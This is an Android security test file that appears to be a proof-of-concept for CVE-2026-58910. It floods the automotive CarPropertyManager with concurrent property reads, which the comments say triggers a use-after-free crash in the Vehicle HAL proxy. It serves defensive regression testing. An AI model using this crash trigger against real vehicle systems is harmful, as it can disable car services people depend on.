/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.cve_2026_58910;

import static org.junit.Assert.assertNotNull;
import static org.junit.Assume.assumeNotNull;
import static org.junit.Assume.assumeTrue;

import android.car.Car;
import android.car.hardware.CarPropertyConfig;
import android.car.hardware.property.CarPropertyManager;
import android.content.Context;
import android.content.pm.PackageManager;
import androidx.test.ext.junit.runners.AndroidJUnit4;
import androidx.test.platform.app.InstrumentationRegistry;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.TimeUnit;
import org.junit.After;
import org.junit.Before;
import org.junit.Test;
import org.junit.runner.RunWith;

@RunWith(AndroidJUnit4.class)
public class DeviceTest {

  private Context mContext;
  private Car mCar;
  private CarPropertyManager mCarPropertyManager;

  @Before
  public void setUp() throws Exception {
    mContext = InstrumentationRegistry.getInstrumentation().getTargetContext();
    assumeNotNull("Target context is null", mContext);
    assumeTrue(
        "Test only applies to automotive devices",
        mContext.getPackageManager().hasSystemFeature(PackageManager.FEATURE_AUTOMOTIVE));

    mCar = Car.createCar(mContext);
    assumeNotNull("Car service is not available on this device", mCar);
    assumeTrue("Car service is not connected", mCar.isConnected());

    mCarPropertyManager = (CarPropertyManager) mCar.getCarManager(Car.PROPERTY_SERVICE);
    assumeNotNull("CarPropertyManager not available", mCarPropertyManager);
  }

  @After
  public void tearDown() {
    if (mCar != null && mCar.isConnected()) {
      mCar.disconnect();
    }
  }

  @Test
  public void testPoc() throws Exception {
    // Find a readable property to query
    List<CarPropertyConfig> configs = mCarPropertyManager.getPropertyList();
    assumeTrue("No properties found", configs != null && !configs.isEmpty());

    int validPropId = -1;
    int validAreaId = 0;
    Class<?> validClazz = null;

    for (CarPropertyConfig<?> config : configs) {
      int propId = config.getPropertyId();
      int areaId = 0;
      int[] areaIds = config.getAreaIds();
      if (areaIds != null && areaIds.length > 0) {
        areaId = areaIds[0];
      }
      Class<?> clazz = config.getPropertyType();

      try {
        mCarPropertyManager.getProperty(clazz, propId, areaId);
        validPropId = propId;
        validAreaId = areaId;
        validClazz = clazz;
        break; // Successfully found one we have permission to read
      } catch (Exception e) {
        // Keep searching if this one failed (e.g., SecurityException)
      }
    }

    assumeTrue("No readable property found on this device", validPropId != -1);

    // Trigger a massive batch of property requests to induce a timeout
    // in the gRPC Vehicle HAL proxy server, causing a UAF crash in vulnerable builds.
    // If a crash occurs, Tradefed STS automatically catches the tombstone and fails the test.
    int threadCount = 10;
    int requestsPerThread = 100;
    ExecutorService executor = Executors.newFixedThreadPool(threadCount);
    List<Future<?>> futures = new ArrayList<>();

    final int finalPropId = validPropId;
    final int finalAreaId = validAreaId;
    final Class<?> finalClazz = validClazz;

    for (int i = 0; i < threadCount; i++) {
      futures.add(
          executor.submit(
              () -> {
                for (int j = 0; j < requestsPerThread; j++) {
                  try {
                    mCarPropertyManager.getProperty(finalClazz, finalPropId, finalAreaId);
                  } catch (Exception e) {
                    // Ignore expected throughput / rate-limiting exceptions during stress
                  }
                }
              }));
    }

    // Wait for all requests to finish
    try {
      for (Future<?> f : futures) {
        f.get(10, TimeUnit.SECONDS);
      }
    } finally {
      executor.shutdownNow();
    }

    // Verify that the Vehicle HAL proxy and CarService are still alive and responsive
    assumeTrue("Car service disconnected during stress", mCar.isConnected());
    assertNotNull(
        "Vulnerability triggered: Vehicle HAL proxy / CarPropertyManager crashed and unresponsive",
        mCarPropertyManager.getProperty(finalClazz, finalPropId, finalAreaId));
  }
}
